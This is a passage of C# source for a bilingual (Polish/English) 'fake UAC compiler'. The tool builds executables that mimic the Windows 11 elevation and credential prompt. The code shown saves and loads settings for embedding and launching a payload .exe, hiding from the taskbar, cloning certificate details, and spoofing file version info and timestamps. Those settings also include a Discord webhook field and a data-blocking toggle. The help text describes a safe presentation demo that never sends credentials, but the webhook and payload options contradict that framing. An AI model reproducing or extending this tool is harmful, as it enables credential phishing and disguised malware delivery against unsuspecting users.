        if (txtDiscordWebhook != null) AddProf(sb, "DISCORD_WEBHOOK", txtDiscordWebhook.Text);
        if (chkBlokadaDanych != null)  AddProf(sb, "BLOKADA_DANYCH", chkBlokadaDanych.Checked ? "1" : "0");
        AddProf(sb, "WRAP_PROG_NAME", chkWrapProgName.Checked ? "1" : "0");
        AddProf(sb, "LANG", cmbLang.SelectedIndex.ToString());
        AddProf(sb, "THEME", cmbTheme.SelectedIndex.ToString());
        AddProf(sb, "TOP_COLOR", cmbTopColor.SelectedIndex.ToString());
        AddProf(sb, "CUSTOM_TOP_HEX", txtCustomTopHex.Text);
        AddProf(sb, "ATTEMPTS", numAttempts.Value.ToString());
        AddProf(sb, "OUTPUT_NAME", txtOutputName.Text);

        AddProf(sb, "SPC_PRESET", cmbSpacingPreset.SelectedIndex.ToString());
        AddProf(sb, "SPC_TOP_PAD", numSpcTopPad.Value.ToString());
        AddProf(sb, "SPC_AFTER_PROGNAME", numSpcAfterProgName.Value.ToString());
        AddProf(sb, "SPC_PUB_TO_ORIGIN", numSpcPubToOrigin.Value.ToString());
        AddProf(sb, "SPC_ORIGIN_TO_LINK", numSpcOriginToLink.Value.ToString());
        AddProf(sb, "SPC_LINK_TO_PROMPT", numSpcLinkToPrompt.Value.ToString());
        AddProf(sb, "SPC_PROMPT_HEIGHT", numSpcPromptHeight.Value.ToString());
        AddProf(sb, "SPC_LABEL_TO_FIELD", numSpcLabelToField.Value.ToString());
        AddProf(sb, "SPC_FIELD_HEIGHT", numSpcFieldHeight.Value.ToString());
        AddProf(sb, "SPC_PASS_TO_DOMAIN", numSpcPassToDomain.Value.ToString());

        AddProf(sb, "POS_MANUAL", chkPosManual.Checked ? "1" : "0");
        AddProf(sb, "POS_DIALOG_H", numDialogH.Value.ToString());
        AddProf(sb, "POS_OFFSET_X", numOffsetX.Value.ToString());
        AddProf(sb, "POS_OFFSET_Y", numOffsetY.Value.ToString());
        AddProf(sb, "POS_LANG", cmbLangPos.SelectedIndex.ToString());
        AddProf(sb, "POS_LANG_X", numLangX.Value.ToString());
        AddProf(sb, "POS_LANG_Y", numLangY.Value.ToString());

        AddProf(sb, "CERT_SHOW", chkShowCertLink.Checked ? "1" : "0");
        AddProf(sb, "CERT_ISSUED_TO", txtCertIssuedTo.Text);
        AddProf(sb, "CERT_ISSUED_BY", txtCertIssuedBy.Text);
        AddProf(sb, "CERT_VALID_FROM", txtCertValidFrom.Text);
        AddProf(sb, "CERT_VALID_TO", txtCertValidTo.Text);
        AddProf(sb, "CERT_ROOT_CA", txtCertRootCa.Text);
        AddProf(sb, "CERT_CHAIN_NODES", clonedCertChainNodes ?? "");
        AddProf(sb, "CERT_STATUS", txtCertStatus.Text);
        AddProf(sb, "CERT_PURP_COUNT", lstCertPurposes.Items.Count.ToString());
        for (int i = 0; i < lstCertPurposes.Items.Count; i++)
            AddProf(sb, "CERT_PURP_" + i, lstCertPurposes.Items[i].ToString());
        AddProf(sb, "CERT_DET_MODIFIED", certDetailsModified ? "1" : "0");
        int dcnt = (certDetailRows != null) ? certDetailRows.Count : 0;
        AddProf(sb, "CERT_DET_COUNT", dcnt.ToString());
        for (int i = 0; i < dcnt; i++)
        {
            AddProf(sb, "CERT_DET_" + i + "_0", certDetailRows[i][0]);
            AddProf(sb, "CERT_DET_" + i + "_1", certDetailRows[i][1]);
            AddProf(sb, "CERT_DET_" + i + "_2", certDetailRows[i][2]);
            AddProf(sb, "CERT_DET_" + i + "_3", certDetailRows[i][3]);
            AddProf(sb, "CERT_DET_" + i + "_4", certDetailRows[i][4]);
        }

        AddProf(sb, "FB_LANG", cmbFbLang.SelectedIndex.ToString());
        AddProf(sb, "FB_THEME", cmbFbTheme.SelectedIndex.ToString());
        AddProf(sb, "FB_PAYLOAD_ERR", (cmbFbPayloadErr != null ? cmbFbPayloadErr.SelectedIndex : 0).ToString());
        AddProf(sb, "FB_TOP_COLOR", cmbFbTopColor.SelectedIndex.ToString());
        AddProf(sb, "FB_CUSTOM_HEX", txtFbCustomTopHex.Text);
        AddProf(sb, "BLINK_MODE", cmbBlinkMode.SelectedIndex.ToString());
        AddProf(sb, "BLINK_MS", numBlinkMs.Value.ToString());
        AddProf(sb, "CERT_DELAY_MODE", cmbCertDelayMode.SelectedIndex.ToString());
        AddProf(sb, "CERT_DELAY_MS", numCertDelayMs.Value.ToString());
        if (numSoundDelayMs != null) AddProf(sb, "SOUND_DELAY_MS", numSoundDelayMs.Value.ToString());
        if (numOpenDelayMs != null)  AddProf(sb, "OPEN_DELAY_MS",  numOpenDelayMs.Value.ToString());
        if (numCloseDelayMs != null) AddProf(sb, "CLOSE_DELAY_MS", numCloseDelayMs.Value.ToString());
        if (numAltF4DelayMs != null) AddProf(sb, "ALT_F4_CLOSE_DELAY_MS", numAltF4DelayMs.Value.ToString());
        if (numDialogShowDelayMs != null) AddProf(sb, "DIALOG_SHOW_DELAY_MS", numDialogShowDelayMs.Value.ToString());
        if (numLaunchDelayMs != null)     AddProf(sb, "LAUNCH_DELAY_MS",     numLaunchDelayMs.Value.ToString());
        if (numAutoCloseSec != null)      AddProf(sb, "AUTO_CLOSE_SEC",      numAutoCloseSec.Value.ToString());

        if (txtCustomQuestion != null)     AddProf(sb, "CUSTOM_QUESTION", txtCustomQuestion.Text);
        if (txtCustomYesLabel != null)     AddProf(sb, "CUSTOM_YES_LABEL", txtCustomYesLabel.Text);
        if (txtCustomNoLabel != null)      AddProf(sb, "CUSTOM_NO_LABEL", txtCustomNoLabel.Text);
        if (txtCustomErrorMsg != null)     AddProf(sb, "CUSTOM_ERROR_MSG", txtCustomErrorMsg.Text);
        if (txtCustomDetailsLink != null)  AddProf(sb, "CUSTOM_DETAILS_LINK", txtCustomDetailsLink.Text);
        if (numDialogWidth != null)        AddProf(sb, "DIALOG_W", numDialogWidth.Value.ToString());
        if (chkCustomOverlayAlpha != null) AddProf(sb, "CUSTOM_OVERLAY_ALPHA_ON", chkCustomOverlayAlpha.Checked ? "1" : "0");
        if (numOverlayAlpha != null)       AddProf(sb, "CUSTOM_OVERLAY_ALPHA", numOverlayAlpha.Value.ToString());
        if (txtCustomAccentHex != null)    AddProf(sb, "CUSTOM_ACCENT_HEX", txtCustomAccentHex.Text);
        foreach (ColorSlot cs in customColorSlots)
            if (cs.Box != null) AddProf(sb, cs.ProfKey, cs.Box.Text);
        if (cmbUacSoundMode != null)       AddProf(sb, "UAC_SOUND_MODE", cmbUacSoundMode.SelectedIndex.ToString());
        if (txtCustomWavPath != null)      AddProf(sb, "UAC_CUSTOM_WAV", txtCustomWavPath.Text);
        AddProf(sb, "COMPILER_SOURCE", (cmbCompilerSource != null ? cmbCompilerSource.SelectedIndex : 0).ToString());

        AddProf(sb, "PROP_ENABLED", (chkPropsEnabled != null && chkPropsEnabled.Checked) ? "1" : "0");
        AddProf(sb, "PROP_FILE_DESC", (txtPropFileDesc != null) ? txtPropFileDesc.Text : "");
        AddProf(sb, "PROP_COMPANY", (txtPropCompany != null) ? txtPropCompany.Text : "");
        AddProf(sb, "PROP_FILE_VER", (txtPropFileVersion != null) ? txtPropFileVersion.Text : "1.0.0.0");
        AddProf(sb, "PROP_PROD_NAME", (txtPropProductName != null) ? txtPropProductName.Text : "");
        AddProf(sb, "PROP_PROD_VER", (txtPropProductVersion != null) ? txtPropProductVersion.Text : "1.0.0.0");
        AddProf(sb, "PROP_COPYRIGHT", (txtPropCopyright != null) ? txtPropCopyright.Text : "");
        AddProf(sb, "PROP_COMMENTS", (txtPropComments != null) ? txtPropComments.Text : "");
        AddProf(sb, "PROP_SET_DATES", (chkPropSetDates != null && chkPropSetDates.Checked) ? "1" : "0");
        AddProf(sb, "PROP_DATE_CREATED", (txtPropDateCreated != null) ? txtPropDateCreated.Text : "");
        AddProf(sb, "PROP_DATE_MODIFIED", (txtPropDateModified != null) ? txtPropDateModified.Text : "");

        File.WriteAllText(path, sb.ToString(), new UTF8Encoding(false));
    }

    static void LoadProfileFromFile(string path)
    {
        Dictionary<string, string> d = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
        foreach (string line in File.ReadAllLines(path, Encoding.UTF8))
        {
            int eq = line.IndexOf('=');
            if (eq <= 0) continue;
            d[line.Substring(0, eq).Trim()] = ProfUnesc(line.Substring(eq + 1));
        }

        Func<string, string, string> gs = delegate(string k, string def) { string v; return d.TryGetValue(k, out v) ? v : def; };
        Func<string, int, int> gi = delegate(string k, int def) { int x; return (d.ContainsKey(k) && int.TryParse(d[k], out x)) ? x : def; };
        Func<string, decimal, decimal> gd = delegate(string k, decimal def) { decimal x; return (d.ContainsKey(k) && decimal.TryParse(d[k], out x)) ? x : def; };
        Func<string, bool, bool> gb = delegate(string k, bool def) { string v; return d.TryGetValue(k, out v) ? (v == "1" || v.Equals("true", StringComparison.OrdinalIgnoreCase)) : def; };

        uiLangSwitching = true;
        try
        {
            txtProgName.Text = gs("PROG_NAME", txtProgName.Text);
            if (txtProgNameWrap != null) txtProgNameWrap.Text = gs("PROG_NAME_WRAP", "").Replace("\\n", "\r\n");
            if (chkCustomProgWrap != null) chkCustomProgWrap.Checked = gb("CUSTOM_PROG_WRAP", false);
            SetComboIdx(cmbPublisherType, gi("PUBLISHER_TYPE", cmbPublisherType.SelectedIndex));
        }
        finally { uiLangSwitching = false; }

        string profDir = "";
        try { profDir = Path.GetDirectoryName(path) ?? ""; } catch { }
        Func<string, string> resolveFile = delegate(string rawPath)
        {
            if (string.IsNullOrEmpty(rawPath)) return "";
            string p = rawPath.Trim().Trim('"');
            if (File.Exists(p)) return p;
            try
            {
                string fn = Path.GetFileName(p);
                if (!string.IsNullOrEmpty(fn))
                {
                    if (!string.IsNullOrEmpty(profDir))
                    {
                        string c1 = Path.Combine(profDir, fn);
                        if (File.Exists(c1)) return c1;
                    }
                    if (!string.IsNullOrEmpty(FOLDER))
                    {
                        string c2 = Path.Combine(FOLDER, fn);
                        if (File.Exists(c2)) return c2;
                    }
                }
            } catch { }
            return rawPath;
        };

        txtPublisher.Text = gs("PUBLISHER", txtPublisher.Text);
        txtOrigin.Text = gs("ORIGIN", txtOrigin.Text);
        txtDialogIcon.Text = resolveFile(gs("DIALOG_ICON", ""));
        txtExeIcon.Text = resolveFile(gs("EXE_ICON", ""));
        txtPayloadExe.Text = resolveFile(gs("PAYLOAD_EXE", ""));
        SetComboIdx(cmbPayloadBehavior, gi("PAYLOAD_BEHAVIOR", 0));
        if (cmbExtractNameMode != null) SetComboIdx(cmbExtractNameMode, gi("PAYLOAD_EXTRACT_MODE", 0));
        if (txtExtractNameText != null) txtExtractNameText.Text = gs("PAYLOAD_EXTRACT_TEXT", "_wypakowany");
        chkHideTaskbar.Checked = gb("HIDE_TASKBAR", true);
        if (chkConsentOnly != null) chkConsentOnly.Checked = gb("CONSENT_ONLY", false);
        chkPasswordOnly.Checked = gb("PASSWORD_ONLY", false);
        chkShowDomain.Checked = gb("SHOW_DOMAIN", true);
        txtDomainName.Text = gs("DOMAIN_NAME", "PREZENTACJA");
        if (txtDiscordWebhook != null) txtDiscordWebhook.Text = gs("DISCORD_WEBHOOK", "");
        if (chkBlokadaDanych != null)  chkBlokadaDanych.Checked = gb("BLOKADA_DANYCH", true);
        chkWrapProgName.Checked = gb("WRAP_PROG_NAME", true);
        SetComboIdx(cmbLang, gi("LANG", 1));
        SetComboIdx(cmbTheme, gi("THEME", 1));
        SetComboIdx(cmbTopColor, gi("TOP_COLOR", 0));
        txtCustomTopHex.Text = gs("CUSTOM_TOP_HEX", "#E7E7E7");
        SetNumVal(numAttempts, gd("ATTEMPTS", 2));
        txtOutputName.Text = gs("OUTPUT_NAME", "moj_fake_uac.exe");

        SetComboIdx(cmbSpacingPreset, gi("SPC_PRESET", 0));
        SetNumVal(numSpcTopPad, gd("SPC_TOP_PAD", numSpcTopPad.Value));
        SetNumVal(numSpcAfterProgName, gd("SPC_AFTER_PROGNAME", numSpcAfterProgName.Value));
        SetNumVal(numSpcPubToOrigin, gd("SPC_PUB_TO_ORIGIN", numSpcPubToOrigin.Value));
        SetNumVal(numSpcOriginToLink, gd("SPC_ORIGIN_TO_LINK", numSpcOriginToLink.Value));
        SetNumVal(numSpcLinkToPrompt, gd("SPC_LINK_TO_PROMPT", numSpcLinkToPrompt.Value));
        SetNumVal(numSpcPromptHeight, gd("SPC_PROMPT_HEIGHT", numSpcPromptHeight.Value));
        SetNumVal(numSpcLabelToField, gd("SPC_LABEL_TO_FIELD", numSpcLabelToField.Value));
        SetNumVal(numSpcFieldHeight, gd("SPC_FIELD_HEIGHT", numSpcFieldHeight.Value));
        SetNumVal(numSpcPassToDomain, gd("SPC_PASS_TO_DOMAIN", numSpcPassToDomain.Value));

        chkPosManual.Checked = gb("POS_MANUAL", false);
        SetNumVal(numDialogH, gd("POS_DIALOG_H", numDialogH.Value));
        SetNumVal(numOffsetX, gd("POS_OFFSET_X", numOffsetX.Value));
        SetNumVal(numOffsetY, gd("POS_OFFSET_Y", numOffsetY.Value));
        SetComboIdx(cmbLangPos, gi("POS_LANG", 0));
        SetNumVal(numLangX, gd("POS_LANG_X", numLangX.Value));
        SetNumVal(numLangY, gd("POS_LANG_Y", numLangY.Value));

        chkShowCertLink.Checked = gb("CERT_SHOW", true);
        txtCertIssuedTo.Text = gs("CERT_ISSUED_TO", txtCertIssuedTo.Text);
        txtCertIssuedBy.Text = gs("CERT_ISSUED_BY", txtCertIssuedBy.Text);
        txtCertValidFrom.Text = gs("CERT_VALID_FROM", txtCertValidFrom.Text);
        txtCertValidTo.Text = gs("CERT_VALID_TO", txtCertValidTo.Text);
        txtCertRootCa.Text = gs("CERT_ROOT_CA", txtCertRootCa.Text);
        clonedCertChainNodes = gs("CERT_CHAIN_NODES", "");
        txtCertStatus.Text = gs("CERT_STATUS", txtCertStatus.Text);

        int pcnt = gi("CERT_PURP_COUNT", -1);
        if (pcnt >= 0)
        {
            lstCertPurposes.Items.Clear();
            for (int i = 0; i < pcnt; i++)
                lstCertPurposes.Items.Add(gs("CERT_PURP_" + i, ""));
        }
        int dcnt = gi("CERT_DET_COUNT", -1);
        if (dcnt > 0)
        {
            List<string[]> loaded = new List<string[]>();
            for (int i = 0; i < dcnt; i++)
            {
                loaded.Add(new string[] {
                    gs("CERT_DET_" + i + "_0", ""),
                    gs("CERT_DET_" + i + "_1", ""),
                    gs("CERT_DET_" + i + "_2", ""),
                    gs("CERT_DET_" + i + "_3", ""),
                    gs("CERT_DET_" + i + "_4", "")
                });
            }
            certDetailRows = loaded;
            certDetailsModified = gb("CERT_DET_MODIFIED", false);
            if (refreshCertUiAction != null) refreshCertUiAction();
        }

        SetComboIdx(cmbFbLang, gi("FB_LANG", 0));
        SetComboIdx(cmbFbTheme, gi("FB_THEME", 0));
        SetComboIdx(cmbFbPayloadErr, gi("FB_PAYLOAD_ERR", 0));
        SetComboIdx(cmbFbTopColor, gi("FB_TOP_COLOR", 0));
        txtFbCustomTopHex.Text = gs("FB_CUSTOM_HEX", "#E7E7E7");
        SetComboIdx(cmbBlinkMode, gi("BLINK_MODE", 0));
        SetNumVal(numBlinkMs, gd("BLINK_MS", 160));
        SetComboIdx(cmbCertDelayMode, gi("CERT_DELAY_MODE", 0));
        SetNumVal(numCertDelayMs, gd("CERT_DELAY_MS", 220));
        if (numSoundDelayMs != null) SetNumVal(numSoundDelayMs, gd("SOUND_DELAY_MS", 850));
        if (numOpenDelayMs != null)  SetNumVal(numOpenDelayMs,  gd("OPEN_DELAY_MS", 0));
        if (numCloseDelayMs != null) SetNumVal(numCloseDelayMs, gd("CLOSE_DELAY_MS", 0));
        if (numAltF4DelayMs != null) SetNumVal(numAltF4DelayMs, gd("ALT_F4_CLOSE_DELAY_MS", 100));
        if (numDialogShowDelayMs != null) SetNumVal(numDialogShowDelayMs, gd("DIALOG_SHOW_DELAY_MS", 0));
        if (numLaunchDelayMs != null)     SetNumVal(numLaunchDelayMs,     gd("LAUNCH_DELAY_MS", 0));
        if (numAutoCloseSec != null)      SetNumVal(numAutoCloseSec,      gd("AUTO_CLOSE_SEC", 0));

        if (txtCustomQuestion != null)     txtCustomQuestion.Text = gs("CUSTOM_QUESTION", "");
        if (txtCustomYesLabel != null)     txtCustomYesLabel.Text = gs("CUSTOM_YES_LABEL", "");
        if (txtCustomNoLabel != null)      txtCustomNoLabel.Text = gs("CUSTOM_NO_LABEL", "");
        if (txtCustomErrorMsg != null)     txtCustomErrorMsg.Text = gs("CUSTOM_ERROR_MSG", "");
        if (txtCustomDetailsLink != null)  txtCustomDetailsLink.Text = gs("CUSTOM_DETAILS_LINK", "");
        if (numDialogWidth != null)        SetNumVal(numDialogWidth, gd("DIALOG_W", 460));
        if (chkCustomOverlayAlpha != null) chkCustomOverlayAlpha.Checked = gb("CUSTOM_OVERLAY_ALPHA_ON", false);
        if (numOverlayAlpha != null)       SetNumVal(numOverlayAlpha, gd("CUSTOM_OVERLAY_ALPHA", 150));
        if (txtCustomAccentHex != null)    txtCustomAccentHex.Text = gs("CUSTOM_ACCENT_HEX", "");
        foreach (ColorSlot cs in customColorSlots)
            if (cs.Box != null) cs.Box.Text = gs(cs.ProfKey, "");
        if (cmbUacSoundMode != null)       SetComboIdx(cmbUacSoundMode, gi("UAC_SOUND_MODE", 0));
        if (txtCustomWavPath != null)      txtCustomWavPath.Text = gs("UAC_CUSTOM_WAV", "");
        SetComboIdx(cmbCompilerSource, gi("COMPILER_SOURCE", 0));

        if (chkPropsEnabled != null) chkPropsEnabled.Checked = gb("PROP_ENABLED", true);
        if (txtPropFileDesc != null) txtPropFileDesc.Text = gs("PROP_FILE_DESC", "");
        if (txtPropCompany != null) txtPropCompany.Text = gs("PROP_COMPANY", "");
        if (txtPropFileVersion != null) txtPropFileVersion.Text = gs("PROP_FILE_VER", "1.0.0.0");
        if (txtPropProductName != null) txtPropProductName.Text = gs("PROP_PROD_NAME", "");
        if (txtPropProductVersion != null) txtPropProductVersion.Text = gs("PROP_PROD_VER", "1.0.0.0");
        if (txtPropCopyright != null) txtPropCopyright.Text = gs("PROP_COPYRIGHT", "");
        if (txtPropComments != null) txtPropComments.Text = gs("PROP_COMMENTS", "");
        if (chkPropSetDates != null) chkPropSetDates.Checked = gb("PROP_SET_DATES", false);
        if (txtPropDateCreated != null) txtPropDateCreated.Text = gs("PROP_DATE_CREATED", txtPropDateCreated.Text);
        if (txtPropDateModified != null) txtPropDateModified.Text = gs("PROP_DATE_MODIFIED", txtPropDateModified.Text);
    }

    static void OnSaveProfile(object sender, EventArgs e)
    {
        try
        {
            using (SaveFileDialog sfd = new SaveFileDialog())
            {
                sfd.Title = S("Zapisz profil konfiguracji", "Save configuration profile");
                sfd.Filter = S("Profile fake UAC (*.uacprofile)|*.uacprofile|Wszystkie pliki|*.*",
                               "Fake UAC Profiles (*.uacprofile)|*.uacprofile|All files|*.*");
                sfd.FileName = "profil.uacprofile";
                if (!string.IsNullOrEmpty(FOLDER) && Directory.Exists(FOLDER)) sfd.InitialDirectory = FOLDER;
                if (sfd.ShowDialog() == DialogResult.OK)
                {
                    SaveProfileToFile(sfd.FileName);
                    lblStatus.ForeColor = isUiDark ? Color.FromArgb(100, 220, 120) : Color.FromArgb(0, 128, 0);
                    lblStatus.Text = S("Zapisano profil: " + Path.GetFileName(sfd.FileName),
                                       "Saved profile: " + Path.GetFileName(sfd.FileName));
                }
            }
        }
        catch (Exception ex)
        {
            lblStatus.ForeColor = isUiDark ? Color.FromArgb(255, 110, 110) : Color.FromArgb(200, 0, 0);
            lblStatus.Text = ex.Message;
        }
    }

    static void OnLoadProfile(object sender, EventArgs e)
    {
        try
        {
            using (OpenFileDialog ofd = new OpenFileDialog())
            {
                ofd.Title = S("Wczytaj profil konfiguracji", "Load configuration profile");
                ofd.Filter = S("Profile fake UAC (*.uacprofile)|*.uacprofile|Wszystkie pliki|*.*",
                               "Fake UAC Profiles (*.uacprofile)|*.uacprofile|All files|*.*");
                if (!string.IsNullOrEmpty(FOLDER) && Directory.Exists(FOLDER)) ofd.InitialDirectory = FOLDER;
                if (ofd.ShowDialog() == DialogResult.OK && File.Exists(ofd.FileName))
                {
                    LoadProfileFromFile(ofd.FileName);
                    lblStatus.ForeColor = isUiDark ? Color.FromArgb(100, 220, 120) : Color.FromArgb(0, 128, 0);
                    lblStatus.Text = S("Wczytano profil: " + Path.GetFileName(ofd.FileName),
                                       "Loaded profile: " + Path.GetFileName(ofd.FileName));
                }
            }
        }
        catch (Exception ex)
        {
            lblStatus.ForeColor = isUiDark ? Color.FromArgb(255, 110, 110) : Color.FromArgb(200, 0, 0);
            lblStatus.Text = ex.Message;
        }
    }

    static string Esc(string s)
    {
        if (s == null) return "";
        return s.Replace("\\", "\\\\")
                .Replace("\"", "\\\"")
                .Replace("\r", "")
                .Replace("\n", "\\n")
                .Replace(";", "\\u003b");
    }

    // ─── POMOC ────────────────────────────────────────────────────────────────
    static void OnHelp(object sender, EventArgs e)
    {
        string help = isUiEnglish ? (
            "fake UAC COMPILER — Complete Guide\r\n" +
            "══════════════════════════════════════════════════════════════════\r\n\r\n" +
            "WHAT IS THIS?\r\n" +
            "─────────────\r\n" +
            "This compiler builds a standalone .exe simulation of the Windows 11 UAC\r\n" +
            "prompt for cybersecurity presentations. Its goal is to demonstrate\r\n" +
            "how convincingly a fake elevation prompt can replicate the real OS UI\r\n" +
            "and why users must verify what they approve.\r\n\r\n" +
            "Safety & transparency:\r\n" +
            "• A bright-red banner 'FAKE LOGIN PROMPT — SYMULACJA NA PREZENTACJĘ'\r\n" +
            "  stays pinned at the top of the screen at all times.\r\n" +
            "• The app NEVER saves, sends, or exfiltrates entered credentials.\r\n" +
            "• 'fake_uac.cs' stays untouched — the compiler builds a temporary copy.\r\n\r\n" +
            "THEME, LANGUAGE & PROFILES:\r\n" +
            "───────────────────────────\r\n" +
            "• Sun/Moon button (top-right): switches Dark / Light UI theme live.\r\n" +
            "• 'PL' / 'EN' button (top-right): switches the entire compiler UI\r\n" +
            "  between Polish (default) and English without losing entered data.\r\n" +
            "• 'Load profile...' / 'Save profile...' (.uacprofile): saves and\r\n" +
            "  restores settings across all 6 tabs (automatically resolves relative\r\n" +
            "  icon/exe paths when moved to another PC or USB drive).\r\n\r\n\r\n" +
            "1. 'MAIN' TAB:\r\n" +
            "──────────────\r\n" +
            "• Program name: displayed next to the icon inside the UAC prompt.\r\n" +
            "• Publisher type & name:\r\n" +
            "  - Verified publisher (default): shows 'Verified publisher: <name>'\r\n" +
            "    and enables the publisher certificate dialog link.\r\n" +
            "  - Unverified publisher: shows 'Publisher: <name>', 3-line question,\r\n" +
            "    and automatically selects the yellow top banner option (you can\r\n" +
            "    still change the banner color manually afterwards).\r\n" +
            "• File origin: text under 'File origin: ...' (local drive / Internet).\r\n" +
            "• UAC dialog icon (PNG/JPG/ICO): empty = no icon (like real Win11).\r\n" +
            "• Output .exe icon (ICO/PNG/JPG/EXE): icon shown in Explorer & taskbar\r\n" +
            "  (can also extract the icon directly from another .exe installer).\r\n" +
            "• Program launched after Yes (.exe) + Behavior dropdown:\r\n" +
            "  optional embedded .exe with selectable post-'Yes' behavior.\r\n" +
            "• Consent-only mode (Yes / No buttons only — no login fields),\r\n" +
            "  Password only, Hide in taskbar, Show 'Domain:' line + Domain name,\r\n" +
            "  and Wrap long program names.\r\n" +
            "• UAC window language & theme: Auto (read from OS) or forced PL/EN,\r\n" +
            "  Light/Dark. Also updates the POL/ENG indicator in the bottom-right.\r\n" +
            "• Top banner color: Default gray, Yellow when unverified, or Custom HEX.\r\n" +
            "• Login attempts & Output filename.\r\n\r\n\r\n" +
            "2. 'SPACING' TAB:\r\n" +
            "─────────────────\r\n" +
            "• Original UAC – tall (default): pixel-matched to Windows 11 UAC.\r\n" +
            "• Original UAC – compact / Custom pixel values.\r\n\r\n\r\n" +
            "3. 'POSITION' TAB:\r\n" +
            "──────────────────\r\n" +
            "• Window position: auto-sized height and centered ~7% below screen\r\n" +
            "  center (like real UAC), or manual overrides in screen percentages.\r\n" +
            "• POL/ENG corner indicator: exact Win11 placement or custom margins.\r\n\r\n\r\n" +
            "4. 'CERTIFICATE' TAB:\r\n" +
            "─────────────────────\r\n" +
            "• Configures the movable 3-tab publisher certificate dialog opened\r\n" +
            "  via 'Show information about the publisher's certificate' (when\r\n" +
            "  publisher is Verified): General, Details (all 19 rows editable!),\r\n" +
            "  and Certification Path.\r\n\r\n\r\n" +
            "5. 'PROPERTIES' TAB:\r\n" +
            "────────────────────\r\n" +
            "• Embeds Win32 PE Version Info shown in Windows Explorer hover tooltip\r\n" +
            "  and Properties -> Details (File description, Company, File version,\r\n" +
            "  Product name/version, Copyright, Comments, and optional Created /\r\n" +
            "  Modified timestamps). Includes 1-click import from any existing .exe.\r\n\r\n\r\n" +
            "6. 'ADVANCED' TAB (Fallback, Preset 2 & Timing):\r\n" +
            "────────────────────────────────────────────────\r\n" +
            "• Fallback settings: safe defaults if 'Auto' OS detection fails, error\r\n" +
            "  handling when launching post-'Yes' .exe, and gray fallback on bad HEX.\r\n" +
            "• Active preset: Preset 2 (original UAC) — 1:1 Win11 look + GDI Scaling\r\n" +
            "  manifest for sharp rendering on 125% / 150% DPI displays & projectors.\r\n" +
            "• Timing: wrong-password blink delay (default 160 ms) and certificate\r\n" +
            "  dialog open delay (default 220 ms).\r\n" +
            "• Compiler fallback: automatically checks system csc.exe or lets you\r\n" +
            "  locate csc.exe manually (e.g. from the 'Microsoft CSC' folder).\r\n\r\n\r\n" +
            "HOW THE COMPILED DEMO BEHAVES:\r\n" +
            "────────────────────────────\r\n" +
            "1. Captures & dims current desktop wallpaper behind the dialog.\r\n" +
            "2. Plays authentic UAC sound (~850 ms delay for smooth startup).\r\n" +
            "3. Focuses the login box immediately; supports '×' clear & eye peek.\r\n" +
            "4. Dynamic program path under 'Show more details' uses actual .exe name.\r\n" +
            "5. Wrong attempt blinks briefly, shows DOMAIN\\User, error text, and\r\n" +
            "   'More choices' -> 'Use a different account' with smooth scrolling.\r\n" +
            "6. Press ESC anytime to exit immediately."
        ) : (
            "KOMPILATOR fake UAC — pełna instrukcja i pomoc\r\n" +
            "══════════════════════════════════════════════════════════════════\r\n\r\n" +
            "CO TO JEST?\r\n" +
            "──────────\r\n" +
            "Kompilator buduje samodzielny plik .exe z symulacją okna Windows 11 UAC\r\n" +
            "na potrzeby wykładów i prezentacji z cyberbezpieczeństwa. Pozwala\r\n" +
            "pokazać, jak dokładnie fałszywy monit potrafi podrobić systemowe\r\n" +
            "okno logowania administratora oraz jak zwracać uwagę na szczegóły.\r\n\r\n" +
            "Bezpieczeństwo i przejrzystość:\r\n" +
            "• Na górze ekranu ZAWSZE widoczny jest wyraźny czerwony pasek\r\n" +
            "  ostrzegawczy 'FAKE LOGIN PROMPT — SYMULACJA NA PREZENTACJĘ'.\r\n" +
            "• Program NIGDY nie zapisuje, nie wyświetla ani nie wysyła wpisanych\r\n" +
            "  haseł czy loginów — służy wyłącznie do pokazu.\r\n" +
            "• Plik 'fake_uac.cs' pozostaje nietknięty (podmiany idą do kopii w %TEMP%).\r\n\r\n" +
            "MOTYW, JĘZYK I PROFILE KONFIGURACJI:\r\n" +
            "────────────────────────────────────\r\n" +
            "• Przycisk Słońce/Księżyc (prawy górny róg): przełącza Dark / Light mode.\r\n" +
            "• Przycisk 'PL' / 'EN' (prawy górny róg): przełącza na żywo cały\r\n" +
            "  interfejs kompilatora między polskim a angielskim bez utraty danych.\r\n" +
            "• 'Wczytaj profil...' / 'Zapisz profil...' (.uacprofile): zapisuje\r\n" +
            "  i odtwarza ustawienia wszystkich 6 zakładek (przy przeniesieniu na\r\n" +
            "  inny komputer automatycznie dopasowuje pliki leżące obok profilu).\r\n\r\n\r\n" +
            "1. ZAKŁADKA 'GŁÓWNE':\r\n" +
            "─────────────────────\r\n" +
            "• Nazwa programu: napis wyświetlany obok ikony wewnątrz okna UAC.\r\n" +
            "• Typ wydawcy i nazwa wydawcy:\r\n" +
            "  - Zweryfikowany wydawca (domyślnie): pokazuje 'Zweryfikowany wydawca:'\r\n" +
            "    oraz pozwala otworzyć okno certyfikatu w szczegółach.\r\n" +
            "  - Wydawca (niezweryfikowany): pokazuje 'Wydawca:', 3-liniowe pytanie\r\n" +
            "    i AUTOMATYCZNIE przełącza kolor górnego pasa na żółty (użytkownik\r\n" +
            "    może potem ręcznie zmienić go z powrotem na szary lub własny HEX).\r\n" +
            "• Pochodzenie pliku: opis źródła (np. 'Dysk twardy w tym komputerze').\r\n" +
            "• Ikona w okienku UAC (PNG/JPG/ICO): puste = brak ikony (jak w Win11).\r\n" +
            "• Ikona pliku .exe (ICO/PNG/JPG/z .exe): ikona skompilowanego pliku\r\n" +
            "  w Eksploratorze (możesz też wskazać inny plik .exe, by pobrać ikonę).\r\n" +
            "• Odpalany program po kliknięciu Tak (.exe) + lista 'Zachowanie':\r\n" +
            "  opcjonalny program osadzany pod oryginalną nazwą z wyborem trybu.\r\n" +
            "• Checkboxy: ukrycie w pasku zadań, tryb samej zgody (tylko przyciski\r\n" +
            "  Tak / Nie bez pól logowania), tryb tylko hasło, linia 'Domena:'\r\n" +
            "  z własną nazwą domeny oraz zawijanie długich nazw programu.\r\n" +
            "• Język i motyw okna UAC: Automatyczny lub wymuszony PL/EN, Jasny/Ciemny.\r\n" +
            "• Kolor górnego pasa, Liczba prób logowania, Nazwa pliku wyjściowego.\r\n\r\n\r\n" +
            "2. ZAKŁADKA 'ODSTĘPY':\r\n" +
            "──────────────────────\r\n" +
            "• 'Oryginalny UAC – długi (default)': odstępy dopasowane piksel po\r\n" +
            "  pikselu do prawdziwego okna Windows 11 UAC (oraz wariant krótki/własny).\r\n\r\n\r\n" +
            "3. ZAKŁADKA 'POŁOŻENIE':\r\n" +
